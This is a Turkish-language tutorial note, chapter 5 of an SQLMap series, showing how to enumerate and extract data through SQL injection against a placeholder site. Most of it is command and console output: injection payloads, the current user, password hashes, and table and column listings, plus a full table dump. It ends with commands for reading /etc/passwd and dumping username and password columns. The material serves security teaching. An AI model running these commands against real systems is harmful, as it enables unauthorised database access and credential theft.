---
title: "Bölüm 5 - Bilgi Toplama"
ana-not: "[[00_SQLMap_İndeks]]"
tarih: 2026-12-19
aliases:
  - SQLMap Bilgi Toplama
tags:
  - siber-guvenlik
  - web
  - sql-injection
  - sqlmap
---

# Bölüm 5 - Bilgi Toplama

> 📚 [İndeks](00_SQLMap_%C4%B0ndeks.md)

## Veritabanı Kullanıcısını Tespit Etmek
Aktif olan veritabanı kullanıcısını tespit etmek için --current-user parametresini kullanacağız.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --current-user
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.8.2#stable}
|_ -| . [)]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 06:31:13 /2024-04-23/

[06:31:13] [INFO] resuming back-end DBMS 'mysql' 
[06:31:13] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[06:31:13] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[06:31:13] [INFO] fetching current user
current user: 'root@localhost'
[06:31:13] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 06:31:13 /2024-04-23/
```
Mevcut veritabanı kullanıcısının root@localhost olduğunu tespit ettik.

## Veritabanı Bilgisini Tespit Etmek
Mevcutta kullanılan veritabanını tespit etmek için --current-db parametresini kullanacağız.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --current-db
        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.8.2#stable}
|_ -| . [']     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 06:34:02 /2024-04-23/

[06:34:02] [INFO] resuming back-end DBMS 'mysql' 
[06:34:02] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[06:34:02] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[06:34:02] [INFO] fetching current database
current database: 'ecliptica_cars'
[06:34:02] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 06:34:02 /2024-04-23/
```
Kullanılan veritabanının ecliptica_cars olduğunu tespit ettik.

## Veritabanı Kullanıcı Parola Hashleri
Veritabanı kullanıcılarının parola hashlerini tespit etmek için --passwords parametresini kullanacağız.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --passwords
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.8.2#stable}
|_ -| . [)]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 06:36:52 /2024-04-23/

[06:36:52] [INFO] resuming back-end DBMS 'mysql' 
[06:36:52] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[06:36:52] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[06:36:52] [INFO] fetching database users password hashes
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] y
do you want to perform a dictionary-based attack against retrieved password hashes? [Y/n/q] Y
[06:37:02] [WARNING] no clear password(s) found
database management system users password hashes:
[*] mysql.infoschema [1]:
    password hash: $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED
[*] mysql.session [1]:
    password hash: $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED
[*] mysql.sys [1]:
    password hash: $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED
[*] root [1]:
    password hash: $A$005$9F\x18w%\x1em\x01\x16<{QE)\x0e\x01{-.\x16s1/1zP3IPug3qiRzNgLGSecDVTc4aDvBIH3dsNU72z8

[06:37:02] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 06:37:02 /2024-04-23/
```
## Veritabanlarını Listelemek
Veritabanı yönetim sisteminde bulunan veritabanlarını tespit etmek için --dbs parametresini kullanacağız.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --dbs
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.8.2#stable}
|_ -| . [(]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 06:50:03 /2024-04-23/

[06:50:03] [INFO] resuming back-end DBMS 'mysql' 
[06:50:03] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[06:50:04] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[06:50:04] [INFO] fetching database names
available databases [5]:
[*] ecliptica_cars
[*] information_schema
[*] mysql
[*] performance_schema
[*] sys

[06:50:04] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 06:50:04 /2024-04-23/
```
## Tabloları Listelemek
Veritabanlarındaki tabloları listelemek için --tables parametresini kullanacağız. Eğer tüm veritabanlarının tabloları yerine spesifik bir veritabanındaki tabloları listelemek istiyorsak -D parametresi ile veritabanı belirtmemiz gerekir.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --tables -D ecliptica_cars
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.8.2#stable}
|_ -| . [,]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 06:51:31 /2024-04-23/

[06:51:31] [INFO] resuming back-end DBMS 'mysql' 
[06:51:31] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[06:51:31] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[06:51:31] [INFO] fetching tables for database: 'ecliptica_cars'
Database: ecliptica_cars
[1 table]
+------+
| cars |
+------+

[06:51:31] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 06:51:31 /2024-04-23/
```
## Tablo Sütunlarını Listelemek
Bir veritabanındaki tablo sütunlarını tespit etmek için --columns parametresini kullanacağız. Belirli bir veritabanının sütunlarını listelemek için -D ile veritabanını, yalnız bir tablonun sütunlarını görmek için ayrıca -T ile tabloyu belirtiriz.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --columns -D ecliptica_cars
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.8.2#stable}
|_ -| . [']     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 07:00:19 /2024-04-23/

[07:00:19] [INFO] resuming back-end DBMS 'mysql' 
[07:00:19] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[07:00:19] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[07:00:19] [INFO] fetching tables for database: 'ecliptica_cars'
[07:00:19] [INFO] fetching columns for table 'cars' in database 'ecliptica_cars'
Database: ecliptica_cars
Table: cars
[4 columns]
+--------+-------------+
| Column | Type        |
+--------+-------------+
| year   | varchar(50) |
| brand  | varchar(50) |
| id     | int         |
| model  | varchar(50) |
+--------+-------------+

[07:00:19] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 07:00:19 /2024-04-23/
```
## Verileri Çekmek
Tablolardaki verileri çekmek için --dump parametresini kullanacağız.

```text
root@workstation:~# sqlmap -u "http://example.com/?search=test" --dump -D ecliptica_cars
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.8.2#stable}
|_ -| . [)]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 07:06:32 /2024-04-23/

[07:06:32] [INFO] resuming back-end DBMS 'mysql' 
[07:06:32] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=volvo' AND 6947=6947 AND 'VbfP'='VbfP

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: search=volvo' AND (SELECT 7336 FROM (SELECT(SLEEP(5)))hEtq) AND 'TDEc'='TDEc

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: search=volvo' UNION ALL SELECT CONCAT(0x7162707a71,0x7359524f465474454f4a41484b7a4c72465472415161464d6d6b687179754f48624d764941576263,0x7176627a71),NULL,NULL,NULL-- -
---
[07:06:32] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0.12
[07:06:32] [INFO] fetching tables for database: 'ecliptica_cars'
[07:06:32] [INFO] fetching columns for table 'cars' in database 'ecliptica_cars'
[07:06:32] [INFO] fetching entries for table 'cars' in database 'ecliptica_cars'
Database: ecliptica_cars
Table: cars
[100 entries]
+-----+---------------+-------------------------+--------+
| id  | brand         | model                   | year   |
+-----+---------------+-------------------------+--------+
| 1   | Toyota        | Xtra                    | 1992   |
| 2   | Volvo         | V50                     | 2007   |
| 3   | Mitsubishi    | Chariot                 | 1995   |
| 4   | Ford          | LTD Crown Victoria      | 1987   |
| 5   | Buick         | Lucerne                 | 2010   |
| 6   | Toyota        | Sienna                  | 2002   |
| 7   | Dodge         | Ram 2500                | 1995   |
| 8   | Cadillac      | SRX                     | 2012   |
| 9   | Kia           | Rio                     | 2003   |
| 10  | Honda         | Accord                  | 2008   |
| 11  | GMC           | Rally Wagon 3500        | 1994   |
| 12  | GMC           | Savana 1500             | 2010   |
| 13  | Mercury       | Cougar                  | 1989   |
| 14  | Saab          | 9-3                     | 2007   |
| 15  | GMC           | 2500 Club Coupe         | 1994   |
| 16  | Ford          | Fusion                  | 2011   |
| 17  | Ford          | F350                    | 2010   |
| 18  | Audi          | TT                      | 2006   |
| 19  | MINI          | Cooper Clubman          | 2010   |
| 20  | Acura         | MDX                     | 2012   |
| 21  | Buick         | Regal                   | 1995   |
| 22  | Ford          | Mustang                 | 1979   |
| 23  | GMC           | 1500 Club Coupe         | 1994   |
| 24  | Lincoln       | Continental Mark VII    | 1985   |
| 25  | Chevrolet     | Avalanche               | 2011   |
| 26  | Ford          | Taurus                  | 1987   |
| 27  | Isuzu         | Rodeo                   | 2004   |
| 28  | Chevrolet     | Impala                  | 2006   |
| 29  | Mercury       | Montego                 | 2006   |
| 30  | Ford          | Taurus                  | 2007   |
| 31  | Oldsmobile    | Cutlass Supreme         | 1992   |
| 32  | Lexus         | GX                      | 2005   |
| 33  | Volkswagen    | Passat                  | 1988   |
| 34  | Mitsubishi    | Challenger              | 2002   |
| 35  | Mazda         | Navajo                  | 1994   |
| 36  | Mazda         | Mazda6                  | 2008   |
| 37  | Dodge         | Ram Van B250            | 1992   |
| 38  | Oldsmobile    | Bravada                 | 1996   |
| 39  | Lexus         | ES                      | 2010   |
| 40  | Chevrolet     | Suburban 1500           | 1995   |
| 41  | Oldsmobile    | Alero                   | 2004   |
| 42  | Nissan        | Maxima                  | 2006   |
| 43  | GMC           | Suburban 2500           | 1998   |
| 44  | Jeep          | Wrangler                | 2006   |
| 45  | Geo           | Metro                   | 1994   |
| 46  | Bentley       | Continental Flying Spur | 2007   |
| 47  | GMC           | Safari                  | 2000   |
| 48  | Lexus         | SC                      | 2009   |
| 49  | Acura         | TL                      | 2000   |
| 50  | Chevrolet     | G-Series 1500           | 1997   |
| 51  | Chevrolet     | Express 1500            | 2007   |
| 52  | BMW           | Z8                      | 2001   |
| 53  | Lexus         | RX                      | 1999   |
| 54  | GMC           | Savana 3500             | 1999   |
| 55  | Plymouth      | Voyager                 | 1999   |
| 56  | Lotus         | Esprit                  | 1986   |
| 57  | GMC           | Sierra 2500             | 2000   |
| 58  | BMW           | X6 M                    | 2013   |
| 59  | Hyundai       | Accent                  | 2012   |
| 60  | Hyundai       | Accent                  | 2011   |
| 61  | Lexus         | IS F                    | 2008   |
| 62  | Nissan        | Maxima                  | 2010   |
| 63  | Pontiac       | Bonneville              | 1998   |
| 64  | Mercury       | Mountaineer             | 2001   |
| 65  | Hummer        | H1                      | 1997   |
| 66  | Ford          | F250                    | 2002   |
| 67  | Pontiac       | Bonneville              | 1993   |
| 68  | Volkswagen    | GTI                     | 1990   |
| 69  | Hyundai       | Accent                  | 2004   |
| 70  | Volkswagen    | Jetta                   | 2002   |
| 71  | Honda         | Insight                 | 2011   |
| 72  | Chevrolet     | Corvette                | 1961   |
| 73  | Mercury       | Grand Marquis           | 1999   |
| 74  | Subaru        | SVX                     | 1997   |
| 75  | Ford          | Taurus                  | 1991   |
| 76  | Saab          | 9-3                     | 2010   |
| 77  | Chrysler      | Crossfire               | 2004   |
| 78  | Ford          | EXP                     | 1987   |
| 79  | Volkswagen    | GTI                     | 2002   |
| 80  | Hyundai       | Azera                   | 2006   |
| 81  | Mercury       | Topaz                   | 1992   |
| 82  | Audi          | A7                      | 2012   |
| 83  | Ford          | Taurus                  | 2002   |
| 84  | Mitsubishi    | Raider                  | 2008   |
| 85  | Honda         | Fit                     | 2012   |
| 86  | Hummer        | H2 SUV                  | 2006   |
| 87  | Subaru        | Alcyone SVX             | 1996   |
| 88  | Audi          | S8                      | 2002   |
| 89  | GMC           | 3500 Club Coupe         | 1998   |
| 90  | Buick         | Roadmaster              | 1994   |
| 91  | Kia           | Sorento                 | 2011   |
| 92  | Dodge         | Ram 1500 Club           | 1995   |
| 93  | Chevrolet     | Express 2500            | 1996   |
| 94  | Oldsmobile    | Achieva                 | 1997   |
| 95  | Mercedes-Benz | CL-Class                | 2010   |
| 96  | Toyota        | Avalon                  | 1998   |
| 97  | Eagle         | Talon                   | 1996   |
| 98  | GMC           | 1500                    | 1997   |
| 99  | Dodge         | Caravan                 | 1985   |
| 100 | Buick         | Reatta                  | 1988   |
+-----+---------------+-------------------------+--------+

[07:06:32] [INFO] table 'ecliptica_cars.cars' dumped to CSV file '/root/.local/share/sqlmap/output/example.com/dump/ecliptica_cars/cars.csv'
[07:06:32] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/example.com'

[*] ending @ 07:06:32 /2024-04-23/
```
## Diğer Bilgi Toplama Parametreleri
Yukarıdaki örneklerin yanında sık kullanılan bilgi toplama parametreleri şunlardır:

| Parametre | Açıklama |
|---|---|
| `--banner` | Veritabanı yönetim sisteminin sürüm bilgisini (banner) getirir |
| `--hostname` | Veritabanı sunucusunun makine adını getirir |
| `--is-dba` | Mevcut kullanıcının veritabanı yöneticisi (DBA) olup olmadığını söyler |
| `--users` | Veritabanı kullanıcılarını listeler |
| `--privileges` | Kullanıcıların yetkilerini listeler (-U ile tek bir kullanıcı seçilebilir) |
| `--roles` | Kullanıcıların rollerini listeler |
| `--schema` | Bütün veritabanlarının yapısını (tablolar ve sütunlar) çıkarır |
| `--count` | Tablolardaki kayıt sayısını getirir |
| `--search` | Adında belirli bir kelime geçen veritabanı, tablo ya da sütunu arar (ör. --search -C pass) |
| `-T / -C` | --dump ile birlikte yalnız belirli bir tabloyu ve sütunları çeker |
| `--where, --start, --stop` | Çekilecek kayıtları bir koşulla ya da sıra aralığıyla sınırlar |
| `--dump-all` | Bütün veritabanlarını çeker; --exclude-sysdbs sistem veritabanlarını dışarıda bırakır |
| `--sql-shell` | Hedef veritabanında sorgu yazabileceğimiz etkileşimli bir SQL kabuğu açar |
| `--file-read` | Yetki varsa sunucudaki bir dosyayı okur (ör. --file-read=/etc/passwd) |

Örneğin yalnız users tablosunun kullanıcı adı ve parola sütunlarını çekmek için:

```bash
sqlmap -u "http://example.com/?search=test" -D ecliptica_cars -T users -C username,password --dump
```
Bölüm tamamlandı

---
> 📚 [İndeks](00_SQLMap_%C4%B0ndeks.md)
